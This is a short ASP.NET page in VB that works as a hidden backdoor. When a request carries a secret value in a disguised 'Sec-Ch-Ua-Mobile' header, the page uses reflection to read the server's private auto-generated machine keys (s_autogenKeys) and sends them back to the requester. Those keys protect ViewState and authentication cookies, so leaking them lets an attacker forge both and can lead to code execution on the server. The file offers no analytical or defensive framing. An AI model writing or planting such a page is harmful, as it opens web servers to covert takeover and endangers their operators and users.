<%@ Page Language="VB" %>
<%@ Import Namespace="System.Reflection" %>
<script runat="server">
Protected Sub Page_Load(sender As Object, e As EventArgs)
    If Request.Headers("Sec-Ch-Ua-Mobile") <> "1122334455667788" Then Return
    Dim field = GetType(System.Web.HttpRuntime).GetField("s_autogenKeys", BindingFlags.NonPublic Or BindingFlags.Static)
    Dim keys = DirectCast(field.GetValue(Nothing), Byte())
    Response.BinaryWrite(keys)
End Sub
</script>
